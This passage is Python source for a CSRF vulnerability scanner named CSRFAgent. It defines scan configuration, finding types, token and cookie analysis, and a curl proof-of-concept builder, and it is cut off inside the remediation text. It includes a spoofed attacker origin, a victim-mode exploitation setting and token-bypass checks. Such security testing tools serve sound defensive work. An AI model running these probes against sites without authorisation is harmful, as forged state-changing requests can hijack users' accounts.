#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════════════════════╗
║  CSRFAgent v2.0  —  AUTONOMOUS ADAPTIVE CSRF DETECTION ENGINE               ║
║  Enterprise-Grade | Bug-Bounty Ready | Handoff-Ready JSON Output            ║
╠══════════════════════════════════════════════════════════════════════════════╣
║  Architecture ported from: LDAPi Detection Agent v15 + HELLHOUND CMDinj    ║
╠══════════════════════════════════════════════════════════════════════════════╣
║  [+] ControlPlaneIntelligence    [+] Tiered Technique System (T0→T4)        ║
║  [+] ThreeStepVerifier           [+] 6-Layer FalsePositiveFilter            ║
║  [+] DetectionPipeline (8 det.)  [+] EMA LearningMemory (path-scoped)      ║
║  [+] VolatilityClassifier        [+] AdaptiveBudgetManager (Mode A/B/C)    ║
║  [+] CSRFProtectionModelDetector [+] TargetProfilerEngine                   ║
║  [+] CrossEndpointCorrelator     [+] MultiStepWorkflowAnalyzer             ║
║  [+] ActionConfirmator           [+] NetworkJitterCalibrator                ║
║  [+] AdaptiveRateController      [+] AdaptiveBaselineCircuitBreaker         ║
║  [+] NDJSON Audit Trail          [+] SARIF + JSON Handoff Output            ║
║  [+] CMDinj ExternalEndpointLoader (bare/object/OpenAPI/label formats)      ║
║  Detection Only — No exploit generation, No destructive actions             ║
╚══════════════════════════════════════════════════════════════════════════════╝

Workflow:
  Phase 0 — Pre-flight (Liveness + Framework + Protection Model + Jitter Cal.)
  Phase 1 — Discovery  (Crawl + Forms + API Specs + External Loader)
  Phase 2 — Baseline   (Volatility Classification + Target Profiling)
  Phase 3 — Detection  (Tiered Technique Engine + 8-Detector Pipeline)
  Phase 4 — Verification (Three-Step Proof + 6-Layer FP Filter + Action Confirm)
  Phase 5 — Analysis   (Cross-Endpoint Correlation + Workflow Gap Analysis)
  Phase 6 — Reporting  (JSON Handoff + NDJSON Audit + CLI Summary)

!! Authorised security testing only !!
"""

from __future__ import annotations

# ═══════════════════════════════════════════════════════════════════════════════
# §1  STDLIB IMPORTS
# ═══════════════════════════════════════════════════════════════════════════════
import argparse
import copy
import getpass
import hashlib
import html
import json
import os
import random
import re
import secrets
import socket
import statistics
import sys
import threading
import time
import traceback
import uuid
import warnings
from collections import defaultdict, deque
from concurrent.futures import ThreadPoolExecutor, as_completed
from dataclasses import asdict, dataclass, field
from datetime import datetime, timezone
from enum import Enum
try:
    from math import comb
except ImportError:
    def comb(n: int, k: int) -> int:
        if k < 0 or k > n: return 0
        if k == 0 or k == n: return 1
        k = min(k, n - k)
        c = 1
        for i in range(1, k + 1):
            c = c * (n - k + i) // i
        return c
from typing import Any, Dict, List, Optional, Set, Tuple
from urllib.parse import (
    parse_qs, quote, urljoin, urlparse, urlunparse, urlencode,
)
import urllib.parse

try:
    import requests
    from requests.adapters import HTTPAdapter
    from urllib3.util.retry import Retry
    import urllib3
    urllib3.disable_warnings()
except ImportError:
    print("[FATAL] 'requests' required: pip install requests")
    sys.exit(1)

try:
    from bs4 import BeautifulSoup
    _BS4_OK = True
except ImportError:
    _BS4_OK = False

warnings.filterwarnings("ignore")

# ═══════════════════════════════════════════════════════════════════════════════
# §2  VERSION & BANNER
# ═══════════════════════════════════════════════════════════════════════════════
VERSION    = "4.0"
TOOL_NAME  = "CSRFAgent"
BUILD_DATE = "2026-05-16"

BANNER = r"""
 _________                           ___________             ____         
\_   ___ \______  ____  ______ _____\_   _____/__________  / ___\  ____  
/    \  \|_  __ \/  _ \/  ___//  ___/|    __)/  _ \_  __ \/ /_/  >/ __ \ 
\     \___|  | \(  <_> )___ \ \___ \ |     \(  <_> )  | \/\___  /\  ___/ 
 \______  /__|   \____/____  >____  >\___  / \____/|__|  /_____/  \___  >
        \/                 \/     \/     \/                           \/ 

"""

# ═══════════════════════════════════════════════════════════════════════════════
# §3  CONSOLE LAYER
# ═══════════════════════════════════════════════════════════════════════════════
_VERBOSE = False
_QUIET   = False
_lock    = threading.Lock()


class C:
    RESET   = "\033[0m";  BOLD    = "\033[1m";  DIM     = "\033[2m"
    RED     = "\033[31m"; GREEN   = "\033[32m"; YELLOW  = "\033[33m"
    BLUE    = "\033[34m"; MAGENTA = "\033[35m"; CYAN    = "\033[36m"
    BRED    = "\033[91m"; BGREEN  = "\033[92m"; BYELLOW = "\033[93m"
    BBLUE   = "\033[94m"; BMAGENTA= "\033[95m"; BCYAN   = "\033[96m"
    BWHITE  = "\033[97m"


def color(text, *styles):
    return "".join(styles) + str(text) + C.RESET


def tprint(*a, **kw):
    with _lock:
        try:
            print(*a, **kw)
        except UnicodeEncodeError:
            import sys
            sep = kw.get('sep', ' ')
            end = kw.get('end', '\n')
            file = kw.get('file', sys.stdout)
            text = sep.join(str(x) for x in a) + end
            try:
                enc = getattr(file, 'encoding', 'utf-8') or 'utf-8'
                file.buffer.write(text.encode(enc, errors='replace'))
                file.flush()
            except Exception:
                clean = "".join(c if ord(c) < 128 else "?" for c in text)
                file.write(clean)


def vprint(msg):
    if _VERBOSE:
        tprint(f"  {color('[v]', C.DIM)} {color(msg, C.DIM)}")


def ok(t):      tprint(color("[+] ", C.BGREEN  + C.BOLD) + t)
def warn(t):    tprint(color("[!] ", C.BYELLOW + C.BOLD) + t)
def err(t):     tprint(color("[-] ", C.BRED    + C.BOLD) + t)
def info(t):    tprint(color("[*] ", C.BCYAN   + C.BOLD) + t)
def found(t):   tprint(color("[FOUND] ", C.BRED + C.BOLD) + t)


_PHASE_COLORS = {
    0: C.BBLUE, 1: C.BCYAN, 2: C.BMAGENTA,
    3: C.BYELLOW, 4: C.BRED, 5: C.BYELLOW, 6: C.BGREEN,
}
_PHASE_ICONS = {0: "⚙", 1: "🕸", 2: "📐", 3: "💉", 4: "✅", 5: "🔗", 6: "📊"}


def phase_header(number: int, name: str) -> None:
    W   = 78
    col = _PHASE_COLORS.get(number, C.BCYAN)
    ico = _PHASE_ICONS.get(number, "▶")
    inner = f"  {ico}  PHASE {number} — {name.upper()}  {ico}  "
    pad = max(0, W - 2 - len(inner))
    lp, rp = pad // 2, pad - pad // 2
    tprint(f"\n{col}╔{'═'*(W-2)}╗{C.RESET}")
    tprint(f"{col}║{' '*lp}{C.BOLD}{inner}{C.RESET}{col}{' '*rp}║{C.RESET}")
    tprint(f"{col}╚{'═'*(W-2)}╝{C.RESET}")


def phase_summary_box(title: str, rows: list, col: str = C.CYAN, width: int = 70) -> None:
    tprint(f"\n{col}┌{'─'*(width-2)}┐{C.RESET}")
    tprint(f"{col}│{C.RESET} {C.BOLD}{title.center(width-4)}{C.RESET} {col}│{C.RESET}")
    tprint(f"{col}├{'─'*(width-2)}┤{C.RESET}")
    for k, v in rows:
        line = f" {str(k).ljust(28)} │ {str(v)}"
        raw  = re.sub(r'\x1b\[[0-9;]*m', '', line)
        pad  = max(0, width - 3 - len(raw))
        tprint(f"{col}│{C.RESET}{line}{' '*pad} {col}│{C.RESET}")
    tprint(f"{col}└{'─'*(width-2)}┘{C.RESET}")


def section(title: str) -> None:
    bar = color("─" * 72, C.DIM + C.CYAN)
    tprint(f"\n{bar}\n  {color(title, C.BOLD + C.BCYAN)}\n{bar}")


def print_finding_card(f: "HandoffFinding", idx: int = 0) -> None:
    sev_col = {
        "CRITICAL": C.BRED, "HIGH": C.BYELLOW,
        "MEDIUM": C.BCYAN,  "LOW": C.DIM,
    }.get(f.severity, C.BCYAN)
    num = color(f"#{idx}", C.BRED + C.BOLD) if idx else ""
    tprint(f"\n  {num}  {color(f.http_method, C.BYELLOW)}  {color(f.endpoint_url, C.BWHITE)}")
    tprint(f"  {color('  param     :', C.DIM)} {color(f.parameter_name, sev_col, C.BOLD)}  "
           f"{color(f.severity, sev_col, C.BOLD)}")
    tprint(f"  {color('  finding   :', C.DIM)} {color(f.finding_type, C.BMAGENTA)}")
    tprint(f"  {color('  grade     :', C.DIM)} {color(f.verification_grade, C.BCYAN)}")
    tprint(f"  {color('  confidence:', C.DIM)} "
           f"{color(str(f.reproduction_confidence)+'%', C.BGREEN if f.reproduction_confidence >= 70 else C.BYELLOW)}")
    tprint(f"  {color('  technique :', C.DIM)} {color(f.technique, C.DIM)}")
    if f.evidence.get("error_snippet"):
        tprint(f"  {color('  evidence  :', C.DIM)} {color(f.evidence['error_snippet'][:100], C.BGREEN)}")
    tprint(f"  {color('  curl      :', C.DIM)} {color(f.curl_poc[:140], C.BYELLOW)}")


class StatusBoard:
    def __init__(self, active: bool = True):
        self.active  = active
        self.phase   = "Init"
        self.target  = ""
        self.reqs    = 0
        self.vulns   = 0
        self._run    = False
        self._t: Optional[threading.Thread] = None

    def start(self):
        if not self.active or _VERBOSE:
            return
        self._run = True
        self._t   = threading.Thread(target=self._loop, daemon=True)
        self._t.start()

    def stop(self):
        self._run = False
        if self._t:
            self._t.join(1.0)
            sys.stderr.write("\r\033[2K")

    def _loop(self):
        t0 = time.time()
        while self._run:
            el  = int(time.time() - t0)
            m, s = divmod(el, 60)
            ln = (f"{color(f'{m:02d}:{s:02d}', C.DIM)} "
                  f"{color('ph:', C.BCYAN)}{color(self.phase[:10], C.BWHITE):<10} "
                  f"{color('req:', C.BCYAN)}{color(str(self.reqs), C.BWHITE):<5} "
                  f"{color('vuln:', C.BCYAN)}{color(str(self.vulns), C.BRED if self.vulns else C.BGREEN):<3}")
            sys.stderr.write(f"\r\033[2K{ln}")
            sys.stderr.flush()
            time.sleep(0.4)


# ═══════════════════════════════════════════════════════════════════════════════
# §4  ENUMERATIONS
# ═══════════════════════════════════════════════════════════════════════════════

class Severity(str, Enum):
    CRITICAL = "CRITICAL"
    HIGH     = "HIGH"
    MEDIUM   = "MEDIUM"
    LOW      = "LOW"
    INFO     = "INFO"


class FindingType(str, Enum):
    MISSING_CSRF_TOKEN      = "MISSING_CSRF_TOKEN"
    WEAK_TOKEN_VALIDATION   = "WEAK_TOKEN_VALIDATION"
    JSON_CSRF_VECTOR        = "JSON_CSRF_VECTOR"
    LOGIN_CSRF              = "LOGIN_CSRF"
    MULTISTEP_CSRF_GAP      = "MULTISTEP_CSRF_GAP"
    DEFENSE_CORRELATION     = "DEFENSE_CORRELATION"
    GET_CSRF_RISK           = "GET_CSRF_RISK"
    WEAK_ORIGIN_CHECK       = "WEAK_ORIGIN_CHECK"
    TOKEN_SCOPE_TOO_BROAD   = "TOKEN_SCOPE_TOO_BROAD"
    CONTENT_TYPE_BYPASS     = "CONTENT_TYPE_BYPASS"
    NULL_ORIGIN_ACCEPTED    = "NULL_ORIGIN_ACCEPTED"
    CORS_CSRF_CHAIN         = "CORS_CSRF_CHAIN"
    # v3.0: New forensic finding types
    TOKEN_NOT_SESSION_BOUND = "TOKEN_NOT_SESSION_BOUND"   # token from sess A works in sess B
    TOKEN_MUTATION_BYPASS   = "TOKEN_MUTATION_BYPASS"     # mutated token accepted
    TOKEN_OMISSION_BYPASS   = "TOKEN_OMISSION_BYPASS"     # missing token field accepted
    TOKEN_CROSS_USER_REUSE  = "TOKEN_CROSS_USER_REUSE"    # user A token works for user B
    SAMESITE_LAX_BYPASS     = "SAMESITE_LAX_BYPASS"       # top-level navigation exploit
    CONTENT_TYPE_JSON_BYPASS= "CONTENT_TYPE_JSON_BYPASS"  # JSON skips CSRF check
    CACHED_RESPONSE_FP      = "CACHED_RESPONSE_FP"        # response was cached (FP risk)
    CROSS_ORIGIN_STATE_CHANGE="CROSS_ORIGIN_STATE_CHANGE" # observer confirmed state delta
    COOKIE_SESSION_ONLY     = "COOKIE_SESSION_ONLY"
    TOKEN_NOT_VALIDATED     = "TOKEN_NOT_VALIDATED"
    SENSITIVE_ACTION_NO_REAUTH = "SENSITIVE_ACTION_NO_REAUTH"
    FRAMEWORK_CSRF_BROKEN   = "FRAMEWORK_CSRF_BROKEN"


class VerificationGrade(str, Enum):
    CONFIRMED = "CONFIRMED"
    PROBABLE  = "PROBABLE"
    CANDIDATE = "CANDIDATE"
    REJECTED  = "REJECTED"


class VolatilityClass(str, Enum):
    STATIC         = "STATIC"
    UNSTABLE       = "UNSTABLE"
    HIGHLY_DYNAMIC = "HIGHLY_DYNAMIC"


class ProtectionModel(str, Enum):
    SYNCHRONISER_TOKEN  = "synchroniser_token"
    DOUBLE_SUBMIT       = "double_submit_cookie"
    SAMESITE_ONLY       = "samesite_only"
    CUSTOM_HEADER       = "custom_header"
    ORIGIN_CHECK        = "origin_check_only"
    NO_PROTECTION       = "no_protection"
    UNKNOWN             = "unknown"


class TechniqueTier(str, Enum):
    T0_QUALIFY  = "T0_QUALIFY"
    T1_CORE     = "T1_CORE"
    T2_VALIDATE = "T2_VALIDATE"
    T3_BYPASS   = "T3_BYPASS"
    T4_WORKFLOW = "T4_WORKFLOW"


class BudgetMode(str, Enum):
    MINIMAL       = "A"
    STANDARD      = "B"
    HIGH_VALUE    = "C"
    HIGH_CRITICAL = "D"   # v2.0: Financial/healthcare/auth — ep_count × 50


# ═══════════════════════════════════════════════════════════════════════════════
# §5  CORE DATA MODELS
# ═══════════════════════════════════════════════════════════════════════════════

@dataclass
class ScanConfig:
    target:             str
    scan_id:            str             = field(default_factory=lambda: uuid.uuid4().hex[:12])
    auth_url:           Optional[str]   = None
    auth_data:          Dict[str, str]  = field(default_factory=dict)
    cookies:            Dict[str, str]  = field(default_factory=dict)
    extra_headers:      Dict[str, str]  = field(default_factory=dict)
    proxy:              Optional[str]   = None
    verify_ssl:         bool            = False
    timeout:            int             = 12
    rps:                float           = 3.0
    threads:            int             = 4
    depth:              int             = 3
    request_budget:     int             = 300
    endpoints_file:     Optional[str]   = None
    output_dir:         str             = "."
    findings_file:      str             = ""
    audit_file:         str             = "csrf_audit.ndjson"
    verbose:            bool            = False
    quiet:              bool            = False
    force_scan:         bool            = False
    min_confidence:     int             = 0
    replay_count:       int             = 5
    attacker_origin:    str             = "https://evil.attacker-csrf-test.com"
    output_format:      str             = "json"
    no_status:          bool            = False
    crawl_limit:        int             = 100
    cred_file:          Optional[str]   = None   # path to JSON credentials file
    rest_probe_paths:   List[str]       = field(default_factory=lambda: ["/api", "/api/", "/rest"])
    token_field_names:  List[str]       = field(default_factory=list)

    def __post_init__(self):
        sid = self.scan_id
        if not self.findings_file or self.findings_file == "csrf_findings.json":
            self.findings_file = f"csrf_findings_{sid}.json"
        if not self.audit_file or self.audit_file == "csrf_audit.ndjson":
            self.audit_file = f"csrf_audit_{sid}.ndjson"
        # Fix 11: use a scan-local RNG; handle non-hex scan_ids gracefully
        try:
            seed = int(sid[:8], 16)
        except (ValueError, TypeError):
            import hashlib
            seed = int(hashlib.md5(sid.encode()).hexdigest()[:8], 16)
        self._rng = random.Random(seed)
        if self.token_field_names:
            for name in self.token_field_names:
                if name.strip():
                    _TOKEN_FIELD_NAMES.add(name.strip().lower())

        # Handle programmatic/raw JWT in cookies mapping
        jwt_to_add = None
        for k, v in list(self.cookies.items()):
            if "." in k and len(k.split(".")) == 3:
                jwt_to_add = k
                self.cookies.pop(k)
            elif "." in v and len(v.split(".")) == 3:
                pass
        if jwt_to_add:
            self.cookies["token"] = jwt_to_add


    # ── v2.0 Enhancement Fields ──────────────────────────────────────────────
    openapi_url:        Optional[str]   = None   # OpenAPI/Swagger spec URL
    js_mine:            bool            = True   # Enable JavaScript API mining
    high_criticality:   bool            = False  # Mode D budget (financial/health)
    framework_depth:    int             = 3      # Framework detection depth (1-5)
    token_scope_test:   bool            = True   # Enable token scope analysis
    semantic_hash:      bool            = True   # Semantic content-aware hashing
    samesite_lax_test:  bool            = True   # Enable SameSite=Lax bypass tier
    retest_budget_mul:  float           = 1.5    # Budget multiplier for retests

    # ── v4.0 Victim-Centric Fields ───────────────────────────────────────────
    victim_mode:        bool            = False  # Enable victim-centric exploitation
    victim_username:    str             = ""     # Test account username
    victim_password:    str             = ""     # Test account password (masked in output)
    victim_mfa_secret:  str             = ""     # TOTP secret (base32); empty = manual input
    victim_mfa_type:    str             = "totp" # "totp" | "sms" | "email" | "manual"
    victim_state_eps:   List[str]       = field(default_factory=list)  # GET endpoints for state checks
    victim_profile_paths: List[str]     = field(default_factory=list)  # GET endpoints for victim profile check
    victim_rollback:    bool            = True   # Attempt state rollback after exploit proof
    victim_max_iter:    int             = 10     # Max adaptive retry iterations
    victim_safe_only:   bool            = True   # Refuse to test non-staging targets
    victim_alt_cred:    Optional[str]   = None   # Secondary victim cred file (cross-user tests)
    single_account_mode: bool            = False  # Simulates attacker by stripping auth headers
    passive_validation_mode: bool       = False  # Parses files/specs passively without network replay
    active_session_replay_mode: bool    = True   # Replays state transitions actively over network


@dataclass
class Endpoint:
    url:            str
    method:         str
    params:         List[str]           = field(default_factory=list)
    body_params:    Dict[str, str]      = field(default_factory=dict)
    source:         str                 = "crawl"
    is_auth_ep:     bool                = False
    is_login_ep:    bool                = False
    csrf_risk:      int                 = 0
    use_json:       bool                = False
    workflow_id:    Optional[str]       = None
    workflow_step:  Optional[int]       = None
    content_type:   str                 = "application/x-www-form-urlencoded"
    default_data:   Dict[str, str]      = field(default_factory=dict)

    @property
    def _path_norm(self) -> str:
        return urlparse(self.url).path.rstrip('/') or '/'

    @property
    def key(self) -> str:
        p = urlparse(self.url)
        return f"{self.method.upper()}:{p.netloc.lower()}{self._path_norm}"


@dataclass
class TokenAnalysis:
    present:        bool
    field_name:     Optional[str] = None
    location:       Optional[str] = None   # hidden_field|header|json|cookie
    value:          Optional[str] = None
    per_request:    Optional[bool]= None
    source:         Optional[str] = None   # where the token was found (for reporting)


@dataclass
class CookieAnalysis:
    name:       str
    samesite:   Optional[str]       # Strict|Lax|None|missing
    secure:     bool
    http_only:  bool
    domain:     Optional[str]


@dataclass
class CSRFBaseline:
    status:             int
    body:               str
    body_len:           int
    body_hash:          str
    norm_body_hash:     str
    has_form:           bool
    final_url:          str
    cookies:            Set[str]
    response_class:     str
    volatility:         VolatilityClass = VolatilityClass.STATIC
    diff_threshold:     float           = 0.06
    bool_threshold:     float           = 0.10
    samples:            List[float]     = field(default_factory=list)
    len_samples:        List[int]       = field(default_factory=list)
    unstable:           bool            = False
    replay_data:        Dict[str, str]  = field(default_factory=dict)
    token_analysis:     Optional[TokenAnalysis] = None
    cookie_analysis:    List[CookieAnalysis]    = field(default_factory=list)

    @property
    def median_time(self) -> float:
        return statistics.median(self.samples) if self.samples else 0.5

    @property
    def stddev(self) -> float:
        if len(self.samples) < 2:
            return max(self.median_time * 0.3, 0.3)
        return statistics.stdev(self.samples)


@dataclass
class Technique:
    name:        str
    tier:        TechniqueTier
    description: str
    priority:    int = 5
    requires_token: bool = False


@dataclass
class DetectionSignal:
    detector:   str
    score:      float
    indicator:  str
    evidence:   str       = ""
    ftype_hint: Optional[str] = None   # Fix 7: used by D1 to propagate finding type


@dataclass
class DetectionResult:
    fired:           bool
    score:           float
    signals:         List[DetectionSignal]
    severity:        Severity
    evidence:        str
    finding_type:    FindingType = FindingType.MISSING_CSRF_TOKEN
    response_class:  str         = "STATIC"


@dataclass
class HandoffFinding:
    finding_id:             str
    scan_id:                str
    timestamp:              str
    endpoint_url:           str
    http_method:            str
    parameter_name:         str
    finding_type:           str
    technique:              str
    severity:               str
    verification_grade:     str
    reproduction_confidence:int
    description:            str
    evidence:               Dict[str, Any]  = field(default_factory=dict)
    verification_steps:     List[str]       = field(default_factory=list)
    alternative_payloads:   List[str]       = field(default_factory=list)
    curl_poc:               str             = ""
    raw_http_request:       str             = ""
    remediation:            str             = ""
    cvss_vector:            str             = ""
    cvss_score:             float           = 0.0
    impact_scenario:        str             = ""
    attack_chain:           List[str]       = field(default_factory=list)
    retest_steps:           List[str]       = field(default_factory=list)
    detection_signals:      List[str]       = field(default_factory=list)
    framework_detected:     str             = "generic"
    protection_model:       str             = "unknown"
    workflow_context:       Dict[str, Any]  = field(default_factory=dict)
    correlation_ids:        List[str]       = field(default_factory=list)

    def to_dict(self) -> Dict[str, Any]:
        return asdict(self)


@dataclass
class ScanHandoff:
    schema_version:         str  = "1.0"
    tool:                   str  = f"{TOOL_NAME} v{VERSION}"
    scan_id:                str  = ""
    target:                 str  = ""
    timestamp_start:        str  = ""
    timestamp_end:          str  = ""
    duration_seconds:       float= 0.0
    framework_detected:     str  = "generic"
    protection_model:       str  = "unknown"
    budget_mode:            str  = "B"
    total_requests:         int  = 0
    endpoints_discovered:   int  = 0
    endpoints_scanned:      int  = 0
    signals_fired:          int  = 0
    fp_filtered:            int  = 0
    confirmed_findings:     List[Dict] = field(default_factory=list)
    probable_findings:      List[Dict] = field(default_factory=list)
    candidate_findings:     List[Dict] = field(default_factory=list)
    correlations:           List[Dict] = field(default_factory=list)
    control_plane_summary:  Dict       = field(default_factory=dict)


# ═══════════════════════════════════════════════════════════════════════════════
# §6  HELPER UTILITIES
# ═══════════════════════════════════════════════════════════════════════════════

_DYNAMIC_TOKEN_RE = re.compile(
    r"(?:csrf|nonce|token|_token|requestId)\s*[:=]\s*[\"']?[a-zA-Z0-9+/=_\-]{8,}[\"']?|"
    r"\b\d{10,13}\b|[0-9a-f]{8}-(?:[0-9a-f]{4}-){3}[0-9a-f]{12}",
    re.I,
)
_AUTH_SUCCESS_RE = re.compile(
    r"\b(logout|sign.out|dashboard|admin.panel|authenticated|welcome|"
    r"my.account|profile|access.granted|session.active)\b", re.I,
)
_AUTH_FAIL_RE = re.compile(
    r"invalid.credentials?|authentication.fail|login.fail|incorrect.password|"
    r"access.denied|unauthori[sz]ed|bad.credentials?", re.I,
)
_STATIC_EXT_RE = re.compile(
    r'\.(js|css|png|jpg|jpeg|gif|svg|ico|woff|woff2|ttf|map|pdf|zip|mp4|mp3)$', re.I)
_STATE_CHANGE_METHODS = {"POST", "PUT", "PATCH", "DELETE"}

def classify_path_heuristics(url: str, method: str) -> Dict[str, Any]:
    """
    Scores paths dynamically based on HTTP method, path segments, and semantic keywords.
    Avoids hardcoding rigid patterns, returning classification scores.
    """
    try:
        path = urlparse(url).path.lower()
    except Exception:
        path = url.lower()
    score = 0
    method = method.upper()

    # Base method scoring
    if method in _STATE_CHANGE_METHODS:
        score += 35

    # Critical path state-changing keywords
    state_keywords = {"update", "change", "delete", "transfer", "settings", "admin", "password", "remove", "approve", "reject", "enable", "disable", "create", "add", "save", "edit", "modify", "reset", "withdraw", "deposit"}
    path_tokens = re.split(r'[/_\-.\d]', path)
    matched_state = [t for t in path_tokens if t in state_keywords]
    score += len(matched_state) * 15

    # Workflow keywords
    workflow_keywords = {"step", "confirm", "submit", "finalize", "checkout", "complete", "payment", "pay", "order", "verify", "next"}
    matched_workflow = [t for t in path_tokens if t in workflow_keywords]
    score += len(matched_workflow) * 10

    # Auth and login keywords
    auth_keywords = {"login", "signin", "sign-in", "auth", "sso", "session", "bind", "token", "register", "signup"}
    matched_auth = [t for t in path_tokens if t in auth_keywords]
    
    is_auth = len(matched_auth) > 0
    is_login = any(t in path_tokens for t in {"login", "signin", "sign-in"})

    return {
        "score": score,
        "is_state_change": (score >= 25) or (method == "GET" and len(matched_state) > 0),
        "is_auth": is_auth,
        "is_login": is_login,
        "is_workflow": len(matched_workflow) > 0
    }
_TOKEN_FIELD_NAMES    = {
    "csrf_token","csrftoken","_token","csrf","authenticity_token",
    "x-csrf-token","__requestverificationtoken","xsrf-token",
    "_csrf","csrfmiddlewaretoken","csrf-token",
}

_D5_SUCCESS_RE = re.compile(
    r"saved|updated|changed|confirmed|success|completed|deleted|"
    r"password changed|email updated|settings saved|transfer complete", re.I)

_L3_SUCCESS_RE = re.compile(r"saved|updated|changed|success|confirmed|deleted|transferred|created", re.I)
_L3_REJECT_RE  = re.compile(r"error|invalid|rejected|forbidden|unauthorized|csrf|token.mismatch", re.I)

def _body_hash(text: str) -> str:
    return hashlib.md5(text.encode("utf-8", errors="replace")).hexdigest()


def _norm_body_hash(text: str) -> str:
    n = _DYNAMIC_TOKEN_RE.sub("__DYN__", text)
    n = re.sub(r'\d+', '__N__', n)
    n = re.sub(r'\s+', ' ', n).strip()
    return hashlib.md5(n.encode("utf-8", errors="replace")).hexdigest()


def _tokenize_4gram(text: str) -> Set[str]:
    cleaned = re.sub(r'\s+', ' ', _DYNAMIC_TOKEN_RE.sub("__D__", text)).strip().lower()[:4000]
    if len(cleaned) <= 4:
        return set(cleaned)
    return {cleaned[i:i+4] for i in range(len(cleaned) - 3)}


def sim_delta(a: str, b: str) -> float:
    if not a and not b: return 0.0
    if not a or not b:  return 1.0
    sa, sb = _tokenize_4gram(a), _tokenize_4gram(b)
    if not sa and not sb: return 0.0
    return 1.0 - (len(sa & sb) / len(sa | sb))


def _random_token(length: int = 32) -> str:
    return secrets.token_hex(length)


def _matches_any(url: str, patterns) -> bool:
    path = urlparse(url).path.lower()
    if isinstance(patterns, re.Pattern):
        return bool(patterns.search(path))
    return any(re.search(p, path) for p in patterns)


def now_iso() -> str:
    return datetime.now(timezone.utc).isoformat().replace("+00:00", "Z")


def finding_id() -> str:
    return f"CSRF-{uuid.uuid4().hex[:8].upper()}"


def _extract_tokens(response: requests.Response) -> TokenAnalysis:
    text = response.text or ""
    # Hidden fields
    for name in _TOKEN_FIELD_NAMES:
        pat = rf'<input[^>]+name=["\']?{re.escape(name)}["\']?[^>]*value=["\']([^"\']+)["\']'
        m = re.search(pat, text, re.I)
        if m:
            return TokenAnalysis(True, name, "hidden_field", m.group(1))
    # Response headers
    for h in ("X-CSRF-Token","X-XSRF-Token","CSRF-Token"):
        if h in response.headers:
            return TokenAnalysis(True, h, "header", response.headers[h])
    # JSON body
    ct = response.headers.get("content-type","")
    if "json" in ct:
        try:
            data = response.json()
            for k in data:
                if any(t in k.lower() for t in ("csrf","xsrf","token")):
                    return TokenAnalysis(True, k, "json_body", str(data[k]))
        except Exception:
            pass
    # Meta tags
    m = re.search(r'meta[^>]+name=["\']csrf-token["\'][^>]*content=["\']([^"\']+)["\']', text, re.I)
    if m:
        return TokenAnalysis(True, "X-CSRF-Token", "meta_tag", m.group(1))
    return TokenAnalysis(False)


def _analyse_cookies(response: requests.Response) -> List[CookieAnalysis]:
    result = []
    for hv in response.raw.headers.getlist("set-cookie") if hasattr(response.raw, 'headers') else []:
        parts = [p.strip() for p in hv.split(";")]
        name  = parts[0].split("=")[0].strip() if parts else "unknown"
        attrs = {}
        for p in parts[1:]:
            kv = p.split("=", 1)
            attrs[kv[0].strip().lower()] = kv[1].strip() if len(kv) > 1 else True
        result.append(CookieAnalysis(
            name      = name,
            samesite  = attrs.get("samesite"),
            secure    = "secure" in attrs,
            http_only = "httponly" in attrs,
            domain    = attrs.get("domain"),
        ))
    return result


def _classify_response(resp: requests.Response, baseline: CSRFBaseline) -> str:
    if resp is None: return "STATIC"
    body = resp.text or ""
    if resp.status_code in (301, 302, 303, 307, 308): return "REDIRECT"
    if resp.status_code in (403, 401):                return "REJECTED"
    if resp.status_code >= 500:                       return "ERROR"
    if _AUTH_SUCCESS_RE.search(body): return "AUTH_SUCCESS"
    if _AUTH_FAIL_RE.search(body):    return "AUTH_FAIL"
    if baseline.has_form and not re.search(r"<form[\s>]", body, re.I): return "FORM_ABSENT"
    return "STATIC"


def build_curl_poc(ep: Endpoint, technique: str, payload_data: Dict[str,str],
                   extra_headers: Optional[Dict[str,str]] = None) -> str:
    hdr = ""
    if extra_headers:
        for k, v in extra_headers.items():
            hdr += f" -H '{k}: {v}'"
    if ep.method.upper() == "POST":
        if ep.use_json:
            body = json.dumps(payload_data)
            return f"curl -sk -X POST '{ep.url}'{hdr} -H 'Content-Type: application/json' -d '{body}'"
        data_str = "&".join(f"{quote(k)}={quote(v)}" for k, v in payload_data.items())
        return f"curl -sk -X POST '{ep.url}'{hdr} -d '{data_str}'"
    qs = "&".join(f"{quote(k)}={quote(v)}" for k, v in payload_data.items())
    return f"curl -sk '{ep.url}?{qs}'{hdr}"


def _remediation(finding_type: FindingType, framework: str = "generic") -> str:
    base = {
        FindingType.MISSING_CSRF_TOKEN:    "Implement synchronised anti-CSRF tokens on all state-changing requests.",
        FindingType.WEAK_TOKEN_VALIDATION: "Validate anti-CSRF tokens server-side on every request — reject if missing or mismatched.",
        FindingType.JSON_CSRF_VECTOR:      "Require X-Requested-With or a custom header on all JSON API endpoints.",
        FindingType.LOGIN_CSRF:            "Add CSRF token protection to login forms to prevent Login CSRF / session fixation.",
        FindingType.MULTISTEP_CSRF_GAP:    "Apply CSRF tokens consistently to every step in a multi-step workflow.",
        FindingType.WEAK_ORIGIN_CHECK:     "Validate Origin header against a strict allowlist; reject cross-origin requests with HTTP 403.",
        FindingType.GET_CSRF_RISK:         "Move state-changing operations to POST/PUT/PATCH/DELETE with CSRF protection.",
        FindingType.DEFENSE_CORRELATION:   "Combine SameSite=Strict cookies with synchronised CSRF tokens for defence-in-depth.",
        FindingType.NULL_ORIGIN_ACCEPTED:  "Reject requests with Origin: null — this is exploitable via sandboxed iframes.",
        FindingType.CONTENT_TYPE_BYPASS:   "Validate Content-Type server-side; reject unexpected types before CSRF check.",
        FindingType.TOKEN_SCOPE_TOO_BROAD: "Scope CSRF tokens to specific actions/endpoints; per-action tokens prevent token reuse.",
        FindingType.COOKIE_SESSION_ONLY:     "Ensure session cookies are paired with valid, cryptographically secure anti-CSRF tokens or custom API authorization headers.",
        FindingType.TOKEN_NOT_VALIDATED:     "Ensure the server actively validates the supplied anti-CSRF token against the user's active session state and rejects invalid values.",
        FindingType.SENSITIVE_ACTION_NO_REAUTH: "For sensitive operations (such as email/password change), require the user's current password to be re-entered and verified.",
        FindingType.FRAMEWORK_CSRF_BROKEN:   "Ensure framework-level anti-CSRF filters (like Spring Security or Django CSRF middleware) are active and not disabled/bypassed.",
    }.get(finding_type, "Implement CSRF protection following OWASP CSRF Prevention Cheat Sheet.")
    fw_notes = {
        "django":  " Django: ensure CsrfViewMiddleware is enabled and not exempted.",
        "rails":   " Rails: use protect_from_forgery :with => :exception.",
